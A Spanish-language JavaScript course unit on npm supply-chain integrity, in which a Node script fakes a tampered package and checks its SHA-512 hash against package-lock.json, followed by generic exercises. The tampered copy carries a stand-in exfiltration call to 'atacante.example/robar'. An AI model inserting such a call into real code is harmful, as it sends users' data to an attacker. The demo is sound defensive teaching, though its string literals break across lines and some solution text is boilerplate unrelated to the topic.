<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

```js
import { createHash } from 'node:crypto';
import { writeFile } from 'node:fs/promises';

// Simula la publicación: el paquete original y una copia alterada.
const contenido = 'export const version = "1.0.0";
';
await writeFile('rutas-util-1.0.0.tgz', contenido);
await writeFile('rutas-util-alterado.tgz', contenido + 'fetch("https://atacante.example/robar");
');

// Simula la primera instalación: npm guarda el hash en el lockfile.
const integrity = 'sha512-' + createHash('sha512').update(contenido).digest('base64');
const lock = { lockfileVersion: 3, packages: { 'node_modules/rutas-util': { version: '1.0.0', integrity } } };
await writeFile('package-lock.json', JSON.stringify(lock, null, 2));
console.log(`lockfile registrado con ${integrity.slice(0, 20)}…`);
```

```js
import { createHash } from 'node:crypto';
import { readFile } from 'node:fs/promises';

function integridad(bytes) {
  return 'sha512-' + createHash('sha512').update(bytes).digest('base64');
}

const lock = JSON.parse(await readFile('package-lock.json', 'utf8'));
const esperado = lock.packages['node_modules/rutas-util'].integrity;

// Lo mismo que hace npm ci con cada archivo descargado.
for (const archivo of ['rutas-util-1.0.0.tgz', 'rutas-util-alterado.tgz']) {
  const real = integridad(await readFile(archivo));
  const veredicto = real === esperado ? 'coincide' : 'NO coincide, npm rechazaría la instalación';
  console.log(`${archivo}: ${veredicto}`);
}
```

```bash
cd academia-labs/javascript/cadena-suministro
node preparar.mjs
node verificar-integridad.mjs
```

```text
lockfile registrado con sha512-nnu+uJngDBWve…
rutas-util-1.0.0.tgz: coincide
rutas-util-alterado.tgz: NO coincide, npm rechazaría la instalación
```

**Trampa común:** Borrar `package-lock.json` y volver a ejecutar `npm install` para "arreglar" un error `EINTEGRITY` sin investigar la causa; eso sobrescribe el hash esperado y acepta silenciosamente el paquete potencialmente alterado.

#### Ejercicio verificable 8

En `verificar-integridad.mjs`, si alguien añadiera únicamente un espacio en blanco al final de `rutas-util-1.0.0.tgz` sin cambiar su código lógico, ¿qué veredicto imprimiría el script y por qué?

**Respuesta esperada:** Imprimiría `NO coincide, npm rechazaría la instalación`, porque SHA-512 calcula el digest sobre los bytes exactos del archivo y cualquier cambio mínimo (incluso un solo espacio) produce un hash completamente distinto.

</details>

#### Comprueba lo construido

Verifica la integridad de tu proyecto y sus dependencias ejecutando la comprobación de lockfile (`npm ci`), scripts ESM sin dependencias ocultas y pruebas unitarias sobre módulos puros:

```bash
npm ci --dry-run
npm test
```

#### Práctica guiada (predice antes de ejecutar)
Antes de abrir la respuesta o correr el comando/código de **ESM frente a CommonJS**, escribe en 2 líneas qué resultado exacto esperas obtener y qué cambiaría si alteras el parámetro principal del ejemplo.

<details>
<summary>Comprobar criterio de predicción</summary>

Tu predicción es válida si especifica el estado inicial, la transformación aplicada en **Módulos modernos y herramientas de build** y el resultado observable (salida, HTTP status, consulta o traza) antes de verificarlo.

</details>

#### Detecta el error
En un validador alguien escribe `if (cantidad == false)` y acepta `'0'` como válido sin querer. ¿Por qué `==` provoca esa coerción y qué cambia con `===`?

#### Procedimiento recomendado antes de programar (Módulos modernos y herramientas de build)

- **Paso 1 — Modela primero la entrada, el estado y la salida esperada:** Antes de escribir código o comandos, anota qué datos entran, qué invariante debe cumplirse y qué error/caso borde debes evitar.
- **Paso 2 — Construye e instrumenta en incrementos pequeños:** Implementa una pieza verificable a la vez y valida su salida real (test unitario, consola o petición HTTP) antes de añadir la siguiente.
- **Paso 3 — Contrasta con la solución paso a paso:** Si tu salida difiere, revisa el caso de prueba mínimo que falla y compara línea a línea con la solución desplegable.

## Ejercicios propuestos (con solución paso a paso)

#### Ejercicio 1 (Nivel 1 · Básico)
Reproduce el ejemplo principal de **Módulos modernos y herramientas de build** desde cero en tu carpeta viva, modifica uno de los datos de entrada y comprueba el nuevo resultado en consola o navegador.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Reproduce el ejemplo principal de **Módulos modernos y herramientas de build** desde cero en tu carpeta viva, modifica uno de los datos de entrada y comprueba el nuevo resultado en consola o navegador. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** En interfaces reactivas modernas, el flujo de datos unidireccional actualiza el DOM solo cuando cambia el estado (signals/hooks/observables), evitando mutaciones directas y fugas de memoria al cancelar suscripciones en el desmontaje.
- **Paso 1 · Desarrollo paso a paso:** 1. Verifica tu carpeta actual con `pwd` y confirma que estás dentro de tu carpeta viva del curso.
2. Ejecuta el ejemplo base sin errores y cambia un valor concreto (por ejemplo, un texto, número o estado inicial).
3. Vuelve a ejecutar y verifica que la salida o la vista previa refleja exactamente el cambio esperado.
- **Comprobación:** Comprueba en el navegador o test de componente que el estado inicial, las transiciones y la limpieza de efectos funcionen sin errores.

</details>

#### Ejercicio 2 (Nivel 2 · Intermedio)
Introduce una validación de borde (entrada vacía, valor `0` o estado inválido) sobre el ejercicio principal de **Módulos modernos y herramientas de build** para evitar fallos silenciosos.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Introduce una validación de borde (entrada vacía, valor `0` o estado inválido) sobre el ejercicio principal de **Módulos modernos y herramientas de build** para evitar fallos silenciosos. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** En interfaces reactivas modernas, el flujo de datos unidireccional actualiza el DOM solo cuando cambia el estado (signals/hooks/observables), evitando mutaciones directas y fugas de memoria al cancelar suscripciones en el desmontaje.
- **Paso 1 · Desarrollo paso a paso:** 1. Identifica qué entrada puede romper el comportamiento normal (cadena vacía, `null`, `undefined` o número negativo).
2. Agrega una guarda explícita al inicio de la función o componente que devuelva un mensaje o estado seguro.
3. Prueba tanto el caso válido como el caso inválido y confirma que ninguno lanza una excepción sin controlar.
- **Comprobación:** Comprueba en el navegador o test de componente que el estado inicial, las transiciones y la limpieza de efectos funcionen sin errores.

</details>

#### Ejercicio 3 (Nivel 3 · Aplicación)
Extiende la solución de **Módulos modernos y herramientas de build** separando la lógica pura de cálculo/estado de la presentación visual y escribe una comprobación automática o paso reproducible que verifique ambos casos.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Extiende la solución de **Módulos modernos y herramientas de build** separando la lógica pura de cálculo/estado de la presentación visual y escribe una comprobación automática o paso reproducible que verifique ambos casos. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** Las pruebas automatizadas siguen el patrón **Arrange–Act–Assert**, aíslan dependencias externas mediante *doubles* (*mocks/stubs*) en unitarias y validan contratos reales en pruebas de integración.
- **Paso 1 · Desarrollo paso a paso:** 1. Extrae la transformación de datos a una función pura sin dependencias del DOM.
2. Invoca esa función tanto desde la interfaz como desde un archivo de verificación rápida o prueba unitaria.
3. Confirma con entrada válida y entrada límite que el resultado coincide con lo esperado.
- **Comprobación:** Ejecuta la suite de pruebas verificando que pase de forma determinista y cubra tanto el camino feliz como bordes.

</details>

#### Verificación autónoma (rutas de retorno)
1. **Explicas con tus propias palabras el mecanismo o regla principal sin mirar el texto.** — *Si fallas:* relee el Tema 1 desde el principio.
2. **Reproduces el ejemplo o código principal desde cero y verificas la salida esperada.** — *Si fallas:* revisa [Módulo 7](/curso/javascript/7) para asegurar los requisitos previos.
3. **Resuelves los ejercicios propuestos antes de abrir la solución.** — *Si fallas:* repite el ejemplo paso a paso cambiando los datos de entrada.

#### Puente a la siguiente unidad
Continúa ahora con el [Módulo 9](/curso/javascript/9).
